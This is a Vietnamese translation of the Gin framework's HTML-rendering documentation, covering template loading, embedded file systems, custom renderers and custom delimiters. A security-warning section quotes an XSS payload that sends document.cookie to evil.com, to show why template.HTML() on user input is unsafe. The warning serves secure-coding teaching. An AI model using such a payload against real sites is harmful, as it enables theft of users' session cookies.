# Hiển thị HTML (HTML rendering)

Gin sử dụng package [html/template](https://pkg.go.dev/html/template) để hiển thị (rendering) HTML. Để biết thêm thông tin về cách sử dụng chúng, bao gồm các trình giữ chỗ (placeholders) có sẵn, hãy xem tài liệu của package [text/template](https://pkg.go.dev/text/template).
Hãy sử dụng hàm `LoadHTMLGlob()` hoặc `LoadHTMLFiles()` để chọn các tệp HTML cần tải.

```go
func main() {
	router := gin.Default()
	router.LoadHTMLGlob("templates/*")
	//router.LoadHTMLFiles("templates/template1.html", "templates/template2.html")
	router.GET("/index", func(c *gin.Context) {
		c.HTML(http.StatusOK, "index.tmpl", gin.H{
			"title": "Main website",
		})
	})
	router.Run(":8080")
}
```

`templates/index.tmpl`

```html
<html>
	<h1>
		{{ .title }}
	</h1>
</html>
```

## Sử dụng các template có cùng tên ở các thư mục khác nhau

```go
func main() {
	router := gin.Default()
	router.LoadHTMLGlob("templates/**/*")
	router.GET("/posts/index", func(c *gin.Context) {
		c.HTML(http.StatusOK, "posts/index.tmpl", gin.H{
			"title": "Posts",
		})
	})
	router.GET("/users/index", func(c *gin.Context) {
		c.HTML(http.StatusOK, "users/index.tmpl", gin.H{
			"title": "Users",
		})
	})
	router.Run(":8080")
}
```

Lưu ý: Vui lòng bọc template HTML của bạn vào trong khối `{{define <template-path>}} {{end}}` và định nghĩa template file của bạn bằng đường dẫn tương đối (relative path) `<template-path>`. Nếu không, GIN sẽ không phân tích cú pháp (parse) các template files một cách chính xác.

`templates/posts/index.tmpl`

```html
{{ define "posts/index.tmpl" }}
<html><h1>
	{{ .title }}
</h1>
<p>Using posts/index.tmpl</p>
</html>
{{ end }}
```

`templates/users/index.tmpl`

```html
{{ define "users/index.tmpl" }}
<html><h1>
	{{ .title }}
</h1>
<p>Using users/index.tmpl</p>
</html>
{{ end }}
```

## Tải các templates từ một `http.FileSystem` (v1.11+)
Nếu các template của bạn được nhúng (embedded) hoặc được cung cấp bởi một `http.FileSystem`, hãy sử dụng hàm `LoadHTMLFS`:

```go
import (
	"embed"
	"io/fs"
	"net/http"

	"github.com/gin-gonic/gin"
)

//go:embed templates
var tmplFS embed.FS

func main() {
	r := gin.Default()
	sub, _ := fs.Sub(tmplFS, "templates")
	r.LoadHTMLFS(http.FS(sub), "**/*.tmpl")
	r.GET("/", func(c *gin.Context) {
		c.HTML(http.StatusOK, "index.tmpl", gin.H{"title": "From FS"})
	})
	r.Run(":8080")
}
```

## Cảnh báo bảo mật: `template.HTML()` bỏ qua tính năng tự động escape (Security warning: template.HTML() bypasses auto-escaping)

Package `html/template` của Go tự động escapes các giá trị được chèn vào bên trong các template để ngăn chặn các cuộc tấn công Cross-Site Scripting (XSS). Tuy nhiên, khi bạn ép kiểu một chuỗi (string) thành `template.HTML()`, bạn đã vô tình bỏ qua lớp bảo vệ này. Nếu chuỗi đó có chứa input (đầu vào) do người dùng cung cấp, kẻ tấn công có thể chèn bất kỳ mã JavaScript tùy ý nào.

Không an toàn (Unsafe) — tuyệt đối không sử dụng `template.HTML()` với user input:

```go
// NGUY HIỂM: attacker có thể kiểm soát userInput, nó có thể là:
// <script>document.location='https://evil.com/?cookie='+document.cookie</script>
c.HTML(http.StatusOK, "page.tmpl", gin.H{
	"content": template.HTML(userInput), // Lỗ hổng XSS!
})
```

An toàn (Safe) — hãy để cho template engine (cỗ máy tạo khuôn mẫu) escape user input một cách tự động:

```go
// AN TOÀN: html/template sẽ escape bất kỳ mã HTML/JS nào nằm trong userInput
c.HTML(http.StatusOK, "page.tmpl", gin.H{
	"content": userInput, // được tự động escape bởi html/template
})
```

Chỉ sử dụng `template.HTML()` cho những nội dung mà bạn hoàn toàn kiểm soát được, chẳng hạn như các đoạn HTML tĩnh (static HTML snippets) được định nghĩa trong mã nguồn của chính bạn. Tuyệt đối không bao giờ sử dụng nó với các giá trị có nguồn gốc từ user input, các trường cơ sở dữ liệu được điền bởi người dùng, hoặc bất kỳ nguồn dữ liệu không đáng tin cậy nào khác.

## Tùy chỉnh Template renderer (Custom Template renderer)
Bạn cũng có thể sử dụng html template render của riêng mình

```go
import "html/template"

func main() {
	router := gin.Default()
	html := template.Must(template.ParseFiles("file1", "file2"))
	router.SetHTMLTemplate(html)
	router.Run(":8080")
}
```

## Tùy chỉnh Delimiters (Custom Delimiters)
Bạn có thể sử dụng delims (dấu phân cách) tùy chỉnh

```go
router := gin.Default()
router.Delims("{[{", "}]}")
router.LoadHTMLGlob("/path/to/templates")
```

Xem chi tiết trong [mã nguồn ví dụ](https://github.com/gin-gonic/examples/tree/master/template).
`main.go`

```go
import (
	"fmt"
	"html/template"
	"net/http"
	"time"

	"github.com/gin-gonic/gin"
)

func formatAsDate(t time.Time) string {
	year, month, day := t.Date()
	return fmt.Sprintf("%d/%02d/%02d", year, month, day)
}

func main() {
	router := gin.Default()
	router.Delims("{[{", "}]}")
	router.SetFuncMap(template.FuncMap{
		"formatAsDate": formatAsDate,
	})
	router.LoadHTMLFiles("./testdata/template/raw.tmpl")
	router.GET("/raw", func(c *gin.Context) {
		c.HTML(http.StatusOK, "raw.tmpl", map[string]interface{}{
			"now": time.Date(2017, 07, 01, 0, 0, 0, 0, time.UTC),
		})
	})
	router.Run(":8080")
}
```

`raw.tmpl`

```html
Date: {[{.now | formatAsDate}]}
```

Kết quả:

```
Date: 2017/07/01
```
